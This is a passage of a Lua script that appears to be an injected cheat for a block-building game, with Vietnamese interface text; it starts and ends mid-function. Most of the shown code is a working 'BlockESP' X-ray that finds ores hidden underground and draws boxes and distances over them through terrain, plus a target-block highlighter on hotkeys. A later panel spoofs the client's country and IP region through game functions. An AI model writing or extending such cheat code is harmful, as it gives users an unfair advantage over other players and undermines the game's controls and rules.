                    local centerBz = self.scanCenterBz

                    while self.scanColIndex <= TOTAL_COLS do
                        local c = self.scanColIndex
                        local offset = SPIRAL_OFFSETS[c]
                        local bx = centerBx + offset.dx
                        local bz = centerBz + offset.dz

                        local added = ScanOneColumn(bx, bz, cfg, minY, maxY, self.foundOresMap)
                        self.totalOresFound = self.totalOresFound + added
                        self.scanColIndex = self.scanColIndex + 1

                        if (self.scanColIndex % 2 == 0) and (os.clock() - startTime >= maxTimePerFrame) then
                            break
                        end
                    end

                    if self.scanColIndex > TOTAL_COLS then
                        self.scanState = "IDLE"
                        self.idleStartTime = os.clock()
                        self:UpdateStatusText()
                    end
                end
            end
            coroutine.yield()
        end
    end

    function BlockESP:CoroutineRenderer()
        local maxTimePerFrame = 0.004
        local root = GRoot:getInstance()
        local scrW = root and root:getWidth() or 1920
        local scrH = root and root:getHeight() or 1080

        while self.enabled do
            if not self.xrayEnabled then
                for j = 1, #self.xrayPool do
                    self.xrayPool[j]:Hide()
                end
                coroutine.yield()
            else
                local cached = self.cachedSortedOres
                if cached and #cached > 0 then
                    local startTime = os.clock()
                    local thickness = self.config.lineThickness or 2
                    local maxDisplay = self.config.maxDisplay
                    local displayCount = (maxDisplay and maxDisplay > 0) and math.min(#cached, maxDisplay) or #cached

                    for i = 1, displayCount do
                        if not self.xrayEnabled then
                            for j = 1, #self.xrayPool do self.xrayPool[j]:Hide() end
                            break
                        end
                        local ore = cached[i]
                        if not ore then break end

                        local eye = self.camEye
                        local lookDir = self.camLookDir
                        if not eye or not lookDir then break end

                        local tag = self:GetXRayTag(i)
                        local cfg = self.XRAY_CONFIG[ore.id] or {color = {r = 1, g = 1, b = 1, a = 1}}
                        local midX, midY, midZ = ore.bx * 100 + 50, ore.by * 100 + 50, ore.bz * 100 + 50

                        local dx = midX - eye.x
                        local dy = midY - eye.y
                        local dz = midZ - eye.z
                        local dist3D = math.sqrt(dx * dx + dy * dy + dz * dz)
                        if dist3D < 10 then dist3D = 10 end
                        local cosAngle = (dx * lookDir.x + dy * lookDir.y + dz * lookDir.z) / dist3D

                        if cosAngle > 0.42 then
                            local curId = fastGetBlockID and fastGetBlockID(ore.bx, ore.by, ore.bz)
                            if curId ~= ore.id then
                                local key = ore.key or ((ore.bx + 32768) * 100000000 + (ore.by * 100000) + (ore.bz + 32768))
                                self.foundOresMap[key] = nil
                                if self.totalOresFound > 0 then self.totalOresFound = self.totalOresFound - 1 end
                                tag:Hide()
                            else
                                local screenBx, screenBy = CurMainPlayer:getPointToScreen(0, 0, midX, ore.by * 100, midZ)
                                local screenTx, screenTy = CurMainPlayer:getPointToScreen(0, 0, midX, (ore.by + 1) * 100, midZ)

                                local margin = 120
                                if screenBx and screenBy and screenTx and screenTy and
                                   screenBx >= -margin and screenBx <= scrW + margin and
                                   screenBy >= -margin and screenBy <= scrH + margin then

                                    local boxH = math.abs(screenBy - screenTy)
                                    if boxH < 8 then boxH = 8 end
                                    if boxH > 1500 then boxH = 1500 end
                                    local boxX, boxY = screenBx - boxH / 2, math.min(screenBy, screenTy)

                                    tag.box2D:setVisible(false)

                                    local oreName = GetBlockName(ore.id)
                                    local color255 = { r = math.floor(cfg.color.r * 255), g = math.floor(cfg.color.g * 255), b = math.floor(cfg.color.b * 255) }
                                    tag.label:setText(string.format("[%s] %dm", oreName, ore.dist))
                                    tag.label:setColor(color255)
                                    tag.label:setPosition(boxX - 25, boxY - 18)
                                    tag.label:setVisible(true)

                                    if #tag.edges3D == 12 then
                                        DrawCube(tag.edges3D, ore.bx, ore.by, ore.bz, eye, lookDir, cfg.color, thickness, scrW, scrH)
                                    end
                                else
                                    tag:Hide()
                                end
                            end
                        else
                            tag:Hide()
                        end

                        if os.clock() - startTime >= maxTimePerFrame then
                            coroutine.yield()
                            startTime = os.clock()
                        end
                    end

                    for j = displayCount + 1, #self.xrayPool do
                        self.xrayPool[j]:Hide()
                    end
                else
                    for j = 1, #self.xrayPool do
                        self.xrayPool[j]:Hide()
                    end
                end
                coroutine.yield()
            end
        end
    end

    function BlockESP:SortNearbyOres(playerBx, playerBy, playerBz)
        local now = os.clock()
        if now - self.lastSortTime < 0.25 then return end
        self.lastSortTime = now

        local sorted = {}
        local rLimitHoriz = (self.config.halfSize or 64) * (self.config.halfSize or 64)

        for key, ore in pairs(self.foundOresMap) do
            local dx = ore.bx - playerBx
            local dz = ore.bz - playerBz
            local hDist2 = dx * dx + dz * dz

            if hDist2 <= rLimitHoriz then
                local dy = ore.by - playerBy
                ore.dist = math.floor(math.sqrt(hDist2 + dy * dy))
                local maxDist = self.config.maxRenderDist or 0
                if maxDist <= 0 or ore.dist <= maxDist then
                    table.insert(sorted, ore)
                end
            else
                if hDist2 > rLimitHoriz * 2.25 then
                    self.foundOresMap[key] = nil
                    if self.totalOresFound > 0 then self.totalOresFound = self.totalOresFound - 1 end
                end
            end
        end

        table.sort(sorted, function(a, b) return a.dist < b.dist end)
        self.cachedSortedOres = sorted
        self:UpdateStatusText()
    end

    function BlockESP:RaycastTargetBlock(eye, look)
        if not self.targetEnabled or not CurMainPlayer then return nil end

        local maxDist = self.config.targetReachDist or 3500
        local lastBx, lastBy, lastBz = nil, nil, nil
        local getBlock = fastGetBlockID

        if not getBlock then return nil end

        local px, py, pz = GetPlayerPos()
        local pBx = px and math.floor(px / 100)
        local pBy = py and math.floor(py / 100)
        local pBz = pz and math.floor(pz / 100)

        for d = 30, maxDist, 10 do
            local curX = eye.x + look.x * d
            local curY = eye.y + look.y * d
            local curZ = eye.z + look.z * d

            local bx = math.floor(curX / 100)
            local by = math.floor(curY / 100)
            local bz = math.floor(curZ / 100)

            if bx ~= lastBx or by ~= lastBy or bz ~= lastBz then
                lastBx, lastBy, lastBz = bx, by, bz

                local isSelf = false
                if d < 120 and pBx and pBy and pBz then
                    if bx == pBx and bz == pBz and (by == pBy or by == pBy + 1 or by == pBy + 2) then
                        isSelf = true
                    end
                end

                if not isSelf then
                    local blockId = getBlock(bx, by, bz)
                    if blockId and blockId > 0 then
                        return {
                            bx = bx, by = by, bz = bz,
                            blockId = blockId,
                            dist = d / 100
                        }
                    end
                end
            end
        end
        return nil
    end

    function BlockESP:Update()
        if not IsInMap() or not self.enabled or not CurMainPlayer then
            self:HideAll()
            return
        end

        if not self.xrayEnabled and not self.targetEnabled then
            self:HideAll()
            return
        end

        local px, py, pz = GetPlayerPos()
        if not px or not py or not pz then
            self:HideAll()
            return
        end

        local pBx = math.floor(px / 100)
        local pBy = math.floor(py / 100)
        local pBz = math.floor(pz / 100)

        if not fastGetBlockID then
            DetectBlockGetter(pBx, pBy, pBz)
        end

        local eyeX, eyeY, eyeZ
        pcall(function()
            if CurMainPlayer.getEyePosition then
                local ep = CurMainPlayer:getEyePosition()
                if ep and ep.x then eyeX, eyeY, eyeZ = ep.x, ep.y, ep.z end
            end
        end)
        if not eyeX then eyeX, eyeY, eyeZ = px, py + 160, pz end

        local look = nil
        pcall(function()
            if CurMainPlayer.getCameraLookDir then look = CurMainPlayer:getCameraLookDir() end
        end)
        if not (look and look.x) and CurMainPlayer.getLookDir then
            pcall(function() look = CurMainPlayer:getLookDir() end)
        end

        if not look or not look.x then
            self:HideAll()
            return
        end

        local lookLen = math.sqrt(look.x * look.x + look.y * look.y + look.z * look.z)
        if lookLen <= 0.0001 then return end
        local eye = {x = eyeX, y = eyeY, z = eyeZ}
        local lookDir = {x = look.x / lookLen, y = look.y / lookLen, z = look.z / lookLen}

        if self.xrayEnabled then
            if not self.scanCoroutine or coroutine.status(self.scanCoroutine) == "dead" then
                self.scanCoroutine = coroutine.create(function() self:CoroutineScanner() end)
            end
            local success, msg = coroutine.resume(self.scanCoroutine)
            if not success and not self.hasLoggedScanError then
                self.hasLoggedScanError = true
                print("[BlockESP ERROR] Lỗi Coroutine Scanner: " .. tostring(msg))
            end

            self:SortNearbyOres(pBx, pBy, pBz)

            self.camEye = eye
            self.camLookDir = lookDir

            if not self.renderCoroutine or coroutine.status(self.renderCoroutine) == "dead" then
                self.renderCoroutine = coroutine.create(function() self:CoroutineRenderer() end)
            end
            local rSuccess, rMsg = coroutine.resume(self.renderCoroutine)
            if not rSuccess and not self.hasLoggedRenderError then
                self.hasLoggedRenderError = true
                print("[BlockESP ERROR] Lỗi Coroutine Render: " .. tostring(rMsg))
            end
        else
            for i = 1, #self.xrayPool do self.xrayPool[i]:Hide() end
        end

        if self.targetEnabled then
            local target = self:RaycastTargetBlock(eye, lookDir)
            if target then
                local root = GRoot:getInstance()
                local scrW = root and root:getWidth() or 1920
                local scrH = root and root:getHeight() or 1080

                local targetColor = self.config.targetColor or {r = 0, g = 0.95, b = 1, a = 1}
                if self.XRAY_CONFIG and self.XRAY_CONFIG[target.blockId] and self.XRAY_CONFIG[target.blockId].color then
                    targetColor = self.XRAY_CONFIG[target.blockId].color
                end
                local targetThickness = self.config.targetThickness or 3

                DrawCube(self.targetEdges, target.bx, target.by, target.bz, eye, lookDir, targetColor, targetThickness, scrW, scrH)

                if self.targetBox2D then
                    self.targetBox2D:setVisible(false)
                end

                if self.targetLabel then
                    local topX = target.bx * 100 + 50
                    local topY = (target.by + 1) * 100 + 10
                    local topZ = target.bz * 100 + 50

                    local sx, sy = CurMainPlayer:getPointToScreen(0, 0, topX, topY, topZ)
                    local bName = GetBlockName(target.blockId)
                    local cardW, cardH = 320, 48
                    local cardX, cardY

                    if sx and sy and sx > -100 and sx < scrW + 100 and sy > -100 and sy < scrH + 100 then
                        cardX = sx - cardW / 2
                        cardY = sy - cardH - 12
                    else
                        cardX = (scrW - cardW) / 2
                        cardY = scrH / 2 - 90
                    end

                    cardX = math.max(15, math.min(cardX, scrW - cardW - 15))
                    cardY = math.max(15, math.min(cardY, scrH - cardH - 15))

                    if self.targetBg then
                        self.targetBg:setPosition(cardX, cardY)
                        self.targetBg:setSize(cardW, cardH)
                        self.targetBg:drawRect(cardW, cardH, 2, targetColor, {r = 0.05, g = 0.08, b = 0.12, a = 0.90})
                        self.targetBg:setVisible(true)
                    end

                    self.targetLabel:setText(string.format(
                        " [%d] %s\n Tọa độ: [%d, %d, %d] | Cách: %.1fm",
                        target.blockId, bName, target.bx, target.by, target.bz, target.dist
                    ))
                    self.targetLabel:setPosition(cardX + 8, cardY + 5)
                    self.targetLabel:setSize(cardW - 16, cardH - 10)
                    self.targetLabel:setVisible(true)
                end
            else
                if self.targetBox2D then self.targetBox2D:setVisible(false) end
                for k = 1, 12 do if self.targetEdges[k] then self.targetEdges[k]:setVisible(false) end end
                if self.targetBg then self.targetBg:setVisible(false) end
                if self.targetLabel then self.targetLabel:setVisible(false) end
            end
        else
            if self.targetBox2D then self.targetBox2D:setVisible(false) end
            for k = 1, 12 do if self.targetEdges[k] then self.targetEdges[k]:setVisible(false) end end
            if self.targetBg then self.targetBg:setVisible(false) end
            if self.targetLabel then self.targetLabel:setVisible(false) end
        end
    end

    function BlockESP:HideAll()
        for i = 1, #self.xrayPool do self.xrayPool[i]:Hide() end
        if self.targetBox2D then self.targetBox2D:setVisible(false) end
        for k = 1, 12 do if self.targetEdges[k] then self.targetEdges[k]:setVisible(false) end end
        if self.targetBg then self.targetBg:setVisible(false) end
        if self.targetLabel then self.targetLabel:setVisible(false) end
    end

    function BlockESP:ToggleXRay()
        self.xrayEnabled = not self.xrayEnabled
        if not self.xrayEnabled then
            for i = 1, #self.xrayPool do self.xrayPool[i]:Hide() end
            self.renderCoroutine = nil
            ShowGameTipsWithoutFilter("#cff5555[X-Ray Quặng] ĐÃ TẮT")
            if not self.targetEnabled then
                self:Stop()
                return
            end
        else
            if not self.enabled then
                self:Start()
            else
                EnsureSpiralOffsets()
                local px, py, pz = GetPlayerPos()
                if px and py and pz then
                    local pBx = math.floor(px / 100)
                    local pBy = math.floor(py / 100)
                    local pBz = math.floor(pz / 100)
                    DetectBlockGetter(pBx, pBy, pBz)
                    self.scanCenterBx = pBx
                    self.scanCenterBz = pBz
                    self:ImmediateFastScan(pBx, pBz)
                    self:SortNearbyOres(pBx, pBy, pBz)
                end
                self.scanColIndex = 1
                self.scanState = "SCANNING"
                self.renderCoroutine = nil
            end
            ShowGameTipsWithoutFilter("#c00ff00[X-Ray Quặng] ĐÃ BẬT")
        end
        self:UpdateStatusText()
    end

    function BlockESP:ToggleTarget()
        self.targetEnabled = not self.targetEnabled
        if not self.targetEnabled then
            if self.targetBox2D then self.targetBox2D:setVisible(false) end
            for k = 1, 12 do if self.targetEdges[k] then self.targetEdges[k]:setVisible(false) end end
            if self.targetBg then self.targetBg:setVisible(false) end
            if self.targetLabel then self.targetLabel:setVisible(false) end
            ShowGameTipsWithoutFilter("#cff5555[Viền Tâm Ngắm] ĐÃ TẮT")
            if not self.xrayEnabled then
                self:Stop()
                return
            end
        else
            if not self.enabled then
                self:Start()
            end
            ShowGameTipsWithoutFilter("#c00ff00[Viền Tâm Ngắm] ĐÃ BẬT")
        end
        self:UpdateStatusText()
    end

    local isF2Down = false
    local isF3Down = false
    local lastF2Toggle = 0
    local lastF3Toggle = 0

    local function CheckHotkeys()
        if not IsInMap() or not BlockESP.enabled then return end
        local pressF2 = IsKeyPressed(BlockESP.config.hotkeyTarget or 113)
        if pressF2 then
            if not isF2Down then
                isF2Down = true
                local now = os.clock()
                if now - lastF2Toggle >= 0.2 then
                    lastF2Toggle = now
                    BlockESP:ToggleTarget()
                end
            end
        else
            isF2Down = false
        end

        local pressF3 = IsKeyPressed(BlockESP.config.hotkeyXRay or 114)
        if pressF3 then
            if not isF3Down then
                isF3Down = true
                local now = os.clock()
                if now - lastF3Toggle >= 0.2 then
                    lastF3Toggle = now
                    BlockESP:ToggleXRay()
                end
            end
        else
            isF3Down = false
        end
    end

    function BlockESP:Start()
        if self.enabled then return end
        EnsureSpiralOffsets()
        self.enabled = true
        self.hasLoggedError = false
        self.hasLoggedScanError = false
        self.hasLoggedRenderError = false
        self:InitUI()

        local px, py, pz = GetPlayerPos()
        if px and py and pz then
            local pBx = math.floor(px / 100)
            local pBy = math.floor(py / 100)
            local pBz = math.floor(pz / 100)
            DetectBlockGetter(pBx, pBy, pBz)
            self.scanCenterBx = pBx
            self.scanCenterBz = pBz
            if self.xrayEnabled then
                self:ImmediateFastScan(pBx, pBz)
                self:SortNearbyOres(pBx, pBy, pBz)
            end
        end
        self.scanColIndex = 1
        self.scanState = self.xrayEnabled and "SCANNING" or "IDLE"
        self:UpdateStatusText()

        self.timerKey = GetInst("MiniUIScheduler"):regGloabel(function()
            local ok, err = pcall(function() BlockESP:Update() end)
            if not ok and not BlockESP.hasLoggedError then
                BlockESP.hasLoggedError = true
                print("[BlockESP ERROR] Lỗi vòng lặp Update: " .. tostring(err))
            end
        end, 0.02)

        _G.BlockESP_KeyTimer = GetInst("MiniUIScheduler"):regGloabel(CheckHotkeys, 0.04)
        self.keyTimerKey = _G.BlockESP_KeyTimer
    end

    function BlockESP:Stop()
        if not self.enabled then return end
        self.enabled = false

        if self.timerKey then
            pcall(function() GetInst("MiniUIScheduler"):unreg(self.timerKey) end)
            self.timerKey = nil
        end

        if self.keyTimerKey or _G.BlockESP_KeyTimer then
            pcall(function() GetInst("MiniUIScheduler"):unreg(self.keyTimerKey or _G.BlockESP_KeyTimer) end)
            self.keyTimerKey = nil
            _G.BlockESP_KeyTimer = nil
        end

        self.scanCoroutine = nil
        self.renderCoroutine = nil

        if self.container then
            pcall(function() self.container:removeFromParent() end)
            self.container = nil
        end

        self.xrayPool = {}
        self.targetEdges = {}
        self.targetBox2D = nil
        self.targetBg = nil
        self.targetLabel = nil
        self.statusLabel = nil
        self.foundOresMap = {}
        self.totalOresFound = 0
        self.cachedSortedOres = {}
    end

    function xray_ore()
        if not IsInMap() then
            ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
            return
        end
        BlockESP:ToggleXRay()
    end

    function xray_target()
        if not IsInMap() then
            ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
            return
        end
        BlockESP:ToggleTarget()
    end
end

do
    if _G.__RegionSwitchUI then
        pcall(function()
            if _G.__RegionSwitchUI.panel and not tolua.isnull(_G.__RegionSwitchUI.panel) then
                _G.__RegionSwitchUI.panel:removeFromParent()
                _G.__RegionSwitchUI.panel:release()
            end
        end)
        _G.__RegionSwitchUI = nil
    end

    local REGION_LIST = {
        { code = "VN",  name = "Việt Nam" },
        { code = "TH",  name = "Thái Lan" },
        { code = "JP",  name = "Nhật Bản" },
        { code = "ID",  name = "Indonesia" },
        { code = "IN",  name = "Server IN" },
        { code = "SG",  name = "Singapore" },
        { code = "TW",  name = "Đài Loan" },
        { code = "HK",  name = "Hồng Kông" },
        { code = "KR",  name = "Hàn Quốc" },
        { code = "CN",  name = "Trung Quốc" },
        { code = "MY",  name = "Malaysia" },
        { code = "PH",  name = "Philippines" },
        { code = "US",  name = "Mỹ (LA)" },
        { code = "USS", name = "Mỹ (Dallas)" },
        { code = "BR",  name = "Brazil" },
        { code = "DE",  name = "Đức" },
        { code = "RU",  name = "Nga" },
        { code = "BH",  name = "Bahrain" },
    }

    local function getRegionRoot()
        local sceneMgr = GetInst and GetInst("MiniUISceneMgr")
        local uiMgr = GetInst and GetInst("MiniUIManager")
        local curRoot = sceneMgr and sceneMgr.getCurrentSceneRootNode and sceneMgr:getCurrentSceneRootNode()
        if (not curRoot or tolua.isnull(curRoot)) and GRoot and GRoot.getInstance then
            curRoot = GRoot:getInstance()
        end
        if (not curRoot or tolua.isnull(curRoot)) and uiMgr and uiMgr.InitUIScene then
            curRoot = uiMgr:InitUIScene()
        end
        return curRoot
    end

    local function applyRegionTopPriority(obj)
        if not obj or tolua.isnull(obj) then return end
        if FS_TOOLTIP and obj.SetFrameStrata then
            pcall(function() obj:SetFrameStrata(FS_TOOLTIP) end)
        elseif FS_HIGH and obj.SetFrameStrata then
            pcall(function() obj:SetFrameStrata(FS_HIGH) end)
        end
        if obj.SetFrameLevel then
            pcall(function() obj:SetFrameLevel(99999) end)
        end
        if obj.setSortingOrder then
            pcall(function() obj:setSortingOrder(999999) end)
        end
    end

    local function getCurrentCountryInfo()
        local c, ip = "--", "--"
        if type(gFunc_getCountry) == "function" then
            local ok, v = pcall(gFunc_getCountry)
            if ok and v and v ~= "" then c = tostring(v) end
        end
        if type(gFunc_getCountryIP) == "function" then
            local ok, v = pcall(gFunc_getCountryIP)
            if ok and v and v ~= "" then ip = tostring(v) end
        end
        return c, ip
    end

    local function InitRegionSwitchUI()
        if _G.__RegionSwitchUI and _G.__RegionSwitchUI.panel and not tolua.isnull(_G.__RegionSwitchUI.panel) then
            return _G.__RegionSwitchUI
        end

        local state = {
            isOpen = false,
            panel = nil,
            btnRefs = {},
        }
        _G.__RegionSwitchUI = state

        local panelW, panelH = 452, 392
        local panel = GComponent:create()
        panel:retain()
        pcall(function() panel:setName("DEADRegionSwitchPanel") end)
        panel.name = "DEADRegionSwitchPanel"
        panel:setSize(panelW, panelH)
        panel:setPosition(180, 110)
        panel:setTouchable(true)
        panel:setDraggable(true)
        panel:setVisible(false)
        applyRegionTopPriority(panel)
        state.panel = panel

        local bg = GGraph:create()
        bg:setSize(panelW, panelH)
        bg:setPosition(0, 0)
        bg:drawRect(panelW, panelH, 1, { r = 0.95, g = 0.35, b = 0.55, a = 0.9 }, { r = 0.06, g = 0.07, b = 0.11, a = 0.96 })
        panel:addChild(bg)

        local header = GComponent:create()
        header:setSize(panelW, 34)
        header:setPosition(0, 0)
        header:setTouchable(true)
        panel:addChild(header)

        local headerBg = GGraph:create()
        headerBg:setSize(panelW, 34)
        headerBg:setPosition(0, 0)
        headerBg:drawRect(panelW, 34, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 0.12, g = 0.14, b = 0.22, a = 0.98 })
        header:addChild(headerBg)

        local accentTop = GGraph:create()
        accentTop:setSize(panelW, 2)
        accentTop:setPosition(0, 0)
        accentTop:drawRect(panelW, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 0.95, g = 0.35, b = 0.55, a = 1.0 })
        header:addChild(accentTop)

        local titleLbl = GBasicTextField:create()
        titleLbl:setSize(panelW - 48, 24)
        titleLbl:setPosition(12, 7)
        titleLbl:setFontSize(14)
        titleLbl:setColor({ r = 255, g = 215, b = 230 })
        titleLbl:setText("CHUYỂN KHU VỰC (Kéo để di chuyển)")
        titleLbl:setTouchable(false)
        header:addChild(titleLbl)

        local closeBtn = GComponent:create()
        closeBtn:setSize(28, 24)
        closeBtn:setPosition(panelW - 34, 5)
        closeBtn:setTouchable(true)
        local closeBg = GGraph:create()
        closeBg:setSize(28, 24)
        closeBg:drawRect(28, 24, 1, { r = 0.9, g = 0.3, b = 0.4, a = 0.9 }, { r = 0.45, g = 0.12, b = 0.18, a = 0.95 })
        closeBtn:addChild(closeBg)
        local closeLbl = GBasicTextField:create()
        closeLbl:setSize(28, 24)
        closeLbl:setPosition(9, 3)
        closeLbl:setFontSize(13)
        closeLbl:setColor({ r = 255, g = 255, b = 255 })
        closeLbl:setText("X")
        closeLbl:setTouchable(false)
        closeBtn:addChild(closeLbl)
        closeBtn:addEventListener(UIEventType_Click, function()
            state.setOpen(false)
        end)
        header:addChild(closeBtn)

        local statusLbl = GBasicTextField:create()
        statusLbl:setSize(panelW - 24, 22)
        statusLbl:setPosition(12, 42)
        statusLbl:setFontSize(13)
        statusLbl:setColor({ r = 130, g = 230, b = 255 })
        statusLbl:setText("Hiện tại: Country = -- | IP = --")
        statusLbl:setTouchable(false)
        panel:addChild(statusLbl)

        local inputTip = GBasicTextField:create()
        inputTip:setSize(95, 24)
        inputTip:setPosition(12, 72)
        inputTip:setFontSize(13)
        inputTip:setColor({ r = 225, g = 230, b = 240 })
        inputTip:setText("Mã khu vực:")
        inputTip:setTouchable(false)
        panel:addChild(inputTip)

        local inpCode = nil
        local inpBg = GGraph:create()
        inpBg:setSize(130, 28)
        inpBg:setPosition(108, 68)
        inpBg:drawRect(130, 28, 1, { r = 0.45, g = 0.55, b = 0.85, a = 0.9 }, { r = 0.12, g = 0.13, b = 0.18, a = 1.0 })
        inpBg:setTouchable(false)
        panel:addChild(inpBg)
        pcall(function()
            if GTextInput and GTextInput.create then
                inpCode = GTextInput:create()
                inpCode:setPosition(114, 71)
                inpCode:setSize(118, 22)
                inpCode:setFontSize(14)
                inpCode:setColor({ r = 255, g = 255, b = 255 })
                if inpCode.setSingleLine then inpCode:setSingleLine(true) end
                inpCode:setText("JP")
                panel:addChild(inpCode)
            end
        end)

        local function refreshStatus()
            local curC, curIP = getCurrentCountryInfo()
            statusLbl:setText("Hiện tại: Country = " .. curC .. " | IP = " .. curIP)
            for _, ref in ipairs(state.btnRefs) do
                local isActive = (string.upper(curC) == ref.code)
                local borderCol = isActive and { r = 0.20, g = 0.95, b = 0.55, a = 1.0 } or { r = 0.24, g = 0.28, b = 0.38, a = 0.85 }
                local fillCol = isActive and { r = 0.10, g = 0.28, b = 0.20, a = 0.98 } or { r = 0.11, g = 0.13, b = 0.19, a = 0.95 }
                ref.bg:drawRect(ref.w, ref.h, 1, borderCol, fillCol)
            end
        end

        local function applyCountry(code, displayName)
            code = tostring(code or ""):gsub("^%s*(.-)%s*$", "%1"):upper()
            if code == "" then
                ShowGameTipsWithoutFilter("#cff4444[Khu vực] Hãy nhập mã quốc gia (VD: VN, TH, JP, US)")
                return
            end
            local country = code
            if gFunc_setCountry then
                gFunc_setCountry(country)
            end
            if gFunc_setCountryIP then
                gFunc_setCountryIP(country)
            end
            if inpCode and not tolua.isnull(inpCode) then
                pcall(function() inpCode:setText(country) end)
            end
            refreshStatus()
            local msgName = displayName and (displayName .. " (" .. country .. ")") or country
            ShowGameTipsWithoutFilter("#c00ff00[Khu vực] Đã chuyển sang: " .. msgName)
        end

        local applyBtn = GComponent:create()
        applyBtn:setSize(94, 28)
        applyBtn:setPosition(246, 68)
        applyBtn:setTouchable(true)
        local applyBg = GGraph:create()
        applyBg:setSize(94, 28)
        applyBg:drawRect(94, 28, 1, { r = 0.30, g = 0.85, b = 0.55, a = 0.9 }, { r = 0.12, g = 0.45, b = 0.28, a = 0.95 })
        applyBtn:addChild(applyBg)
        local applyLbl = GBasicTextField:create()
        applyLbl:setSize(94, 28)
        applyLbl:setPosition(18, 5)
        applyLbl:setFontSize(13)
        applyLbl:setColor({ r = 255, g = 255, b = 255 })
        applyLbl:setText("Áp dụng")
        applyLbl:setTouchable(false)
        applyBtn:addChild(applyLbl)
        applyBtn:addEventListener(UIEventType_Click, function()
            local txt = ""
            if inpCode and not tolua.isnull(inpCode) and inpCode.getText then
                txt = inpCode:getText()
            end
            applyCountry(txt, nil)
        end)
        panel:addChild(applyBtn)

        local refreshBtn = GComponent:create()
        refreshBtn:setSize(92, 28)
        refreshBtn:setPosition(348, 68)
        refreshBtn:setTouchable(true)
        local refreshBg = GGraph:create()
        refreshBg:setSize(92, 28)
        refreshBg:drawRect(92, 28, 1, { r = 0.35, g = 0.55, b = 0.85, a = 0.85 }, { r = 0.14, g = 0.20, b = 0.32, a = 0.95 })
        refreshBtn:addChild(refreshBg)
        local refreshLbl = GBasicTextField:create()
        refreshLbl:setSize(92, 28)
        refreshLbl:setPosition(14, 5)
        refreshLbl:setFontSize(13)
        refreshLbl:setColor({ r = 230, g = 240, b = 255 })
        refreshLbl:setText("Làm mới")
        refreshLbl:setTouchable(false)
        refreshBtn:addChild(refreshLbl)
        refreshBtn:addEventListener(UIEventType_Click, function()
            refreshStatus()
            local curC, curIP = getCurrentCountryInfo()
            ShowGameTipsWithoutFilter("#c00ffff[Khu vực] Hiện tại: " .. curC .. " / IP: " .. curIP)
        end)
        panel:addChild(refreshBtn)

        local cols = 3
        local btnW, btnH = 136, 36
        local gapX, gapY = 10, 8
        local startX, startY = 12, 108

        for idx, region in ipairs(REGION_LIST) do
            local col = (idx - 1) % cols
            local row = math.floor((idx - 1) / cols)
            local bx = startX + col * (btnW + gapX)
            local by = startY + row * (btnH + gapY)

            local rBtn = GComponent:create()
            rBtn:setSize(btnW, btnH)
            rBtn:setPosition(bx, by)
            rBtn:setTouchable(true)

            local rBg = GGraph:create()
            rBg:setSize(btnW, btnH)
            rBg:drawRect(btnW, btnH, 1, { r = 0.24, g = 0.28, b = 0.38, a = 0.85 }, { r = 0.11, g = 0.13, b = 0.19, a = 0.95 })
            rBtn:addChild(rBg)

            local rLbl = GBasicTextField:create()
            rLbl:setSize(btnW - 10, btnH - 4)
            rLbl:setPosition(6, 9)
            rLbl:setFontSize(12)
            rLbl:setColor({ r = 240, g = 244, b = 252 })
            rLbl:setText(region.code .. " - " .. region.name)
            rLbl:setTouchable(false)
            pcall(function() rLbl:setSingleLine(true) end)
            rBtn:addChild(rLbl)

            if UIEventType_TouchBegin then
                rBtn:addEventListener(UIEventType_TouchBegin, function()
                    rBg:drawRect(btnW, btnH, 1, { r = 0.95, g = 0.35, b = 0.55, a = 1.0 }, { r = 0.20, g = 0.18, b = 0.28, a = 1.0 })
                end)
            end
            if UIEventType_TouchEnd then
                rBtn:addEventListener(UIEventType_TouchEnd, function()
                    refreshStatus()
                end)
            end
            rBtn:addEventListener(UIEventType_Click, function()
                applyCountry(region.code, region.name)
            end)

            panel:addChild(rBtn)
            table.insert(state.btnRefs, { code = region.code, bg = rBg, w = btnW, h = btnH })
        end

        local footLbl = GBasicTextField:create()
        footLbl:setSize(panelW - 24, 20)
        footLbl:setPosition(12, panelH - 24)
        footLbl:setFontSize(11)
        footLbl:setColor({ r = 175, g = 185, b = 205 })
        footLbl:setText("Chọn khu vực hoặc nhập mã (VD: VN, JP, TH, ID, US, KR, SG...)")
        footLbl:setTouchable(false)
        panel:addChild(footLbl)

        state.setOpen = function(open)
            state.isOpen = open == true
            local curRoot = getRegionRoot()
            if curRoot and not tolua.isnull(curRoot) and panel:getParent() ~= curRoot then
                pcall(function()
                    panel:removeFromParent()
                    curRoot:addChild(panel)
                end)
            end
            if state.isOpen then
                refreshStatus()
                local curC = getCurrentCountryInfo()
                if curC ~= "--" and inpCode and not tolua.isnull(inpCode) then
                    pcall(function() inpCode:setText(curC) end)
                end
                applyRegionTopPriority(panel)
            end
            panel:setVisible(state.isOpen)
        end

        local root = getRegionRoot()
        if root and not tolua.isnull(root) then
            root:addChild(panel)
        end
        return state
    end

    function chuyen_khu_vuc()
        local state = InitRegionSwitchUI()
        if not state then return end
        state.setOpen(not state.isOpen)
    end
end

_G.DEADUI_SessionId = (_G.DEADUI_SessionId or 0) + 1
local currentSessionId = _G.DEADUI_SessionId

local function GetActiveUIRoot()
    local sceneMgr = GetInst and GetInst("MiniUISceneMgr")
    local uiMgr = GetInst and GetInst("MiniUIManager")
    local curRoot = sceneMgr and sceneMgr.getCurrentSceneRootNode and sceneMgr:getCurrentSceneRootNode()
    if (not curRoot or tolua.isnull(curRoot)) and GRoot and GRoot.getInstance then
        curRoot = GRoot:getInstance()
    end
    if (not curRoot or tolua.isnull(curRoot)) and uiMgr and uiMgr.InitUIScene then
        curRoot = uiMgr:InitUIScene()
    end
    return curRoot
end

local function ApplyTopPriority(obj, sortingOrder)
    if not obj or tolua.isnull(obj) then return end
    if FS_TOOLTIP and obj.SetFrameStrata then
        pcall(function() obj:SetFrameStrata(FS_TOOLTIP) end)
    elseif FS_HIGH and obj.SetFrameStrata then
        pcall(function() obj:SetFrameStrata(FS_HIGH) end)
    end
    if obj.SetFrameLevel then
        pcall(function() obj:SetFrameLevel(99999) end)
    end
    if obj.setSortingOrder then
        pcall(function() obj:setSortingOrder(sortingOrder or 999998) end)
    end
end

local function CleanupCardsInRoot(root)
    if not root or tolua.isnull(root) then return end
    pcall(function()
        if root.numChildren then
            local count = type(root.numChildren) == "function" and root:numChildren() or root.numChildren
            for i = count - 1, 0, -1 do
                local child = root:getChildAt(i)
